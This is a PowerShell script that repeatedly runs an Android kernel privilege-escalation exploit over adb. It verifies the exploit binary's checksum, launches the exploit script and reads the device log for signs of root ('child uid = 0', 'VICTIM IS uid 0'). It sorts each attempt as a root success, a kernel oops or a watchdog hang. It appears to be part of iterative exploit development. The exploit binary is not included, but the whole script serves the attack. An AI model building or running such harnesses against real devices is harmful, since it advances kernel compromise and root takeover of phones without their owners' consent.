# Round 103 sweep: minimal chain + ghost disarm, classified per run.
#   clean : the log has "child uid" (the exploit survived and the victim reported)
#   oops  : pstore has "Internal error" (kernel fault)
#   hang  : neither, and the device rebooted (watchdog; the undisarmed-ghost shape)
param([int]$Attempts = 5)
$ErrorActionPreference = 'Continue'
$adb = 'adb'
$md5 = 'a684cf90bebedcdda65746e2b4cbef7a'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 4; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

$tally = @{ clean = 0; oops = 0; hang = 0; land = 0 }
for ($n = 1; $n -le $Attempts; $n++) {
    if (-not (Wait-Boot)) { Write-Output "attempt ${n}: device never booted"; break }
    $got = (& $adb shell "md5sum /data/local/tmp/glkMS" 2>$null) -join ''
    if ($got -notmatch $md5) {
        Write-Output "attempt ${n}: binary md5 mismatch, skipping"
        continue
    }
    $null = & $adb shell "chmod 755 /data/local/tmp/glkMS; sh /data/local/tmp/l5_ng.sh" 2>&1
    Start-Sleep -Seconds 2
    $log = (& $adb shell "cat /data/local/tmp/l5_r113.log 2>/dev/null" 2>$null) -join "`n"
    if (-not $log -or $log.Length -lt 300) {
        if (-not (Wait-Boot)) { $tally.hang++; Write-Output "attempt ${n}: hang (reboot, no log)"; continue }
    }
    $uid = [regex]::Matches($log, 'child uid = \d+') | Select-Object -Last 1
    $victim = $log -match 'VICTIM IS uid 0'
    $oops = (& $adb shell "grep -c 'Internal error' /sys/fs/pstore/console-ramoops-0 2>/dev/null" 2>$null) -join ''
    if ($victim -or ($uid -and $uid.Value -match '= 0$')) {
        $tally.clean++; $tally.land++; Write-Output "attempt ${n}: *** L5 ***"
        break
    }
    elseif ($oops -match '^[1-9]') {
        $tally.oops++; Write-Output "attempt ${n}: kernel oops"
    }
    elseif ($uid) {
        $tally.clean++; Write-Output ("attempt ${n}: clean miss (" + $uid.Value + ")")
    }
    else {
        $tally.hang++; Write-Output "attempt ${n}: hang / no verdict"
    }
}
Write-Output ''
Write-Output ("summary: clean={0} land={1} oops={2} hang={3}" -f $tally.clean, $tally.land, $tally.oops, $tally.hang)
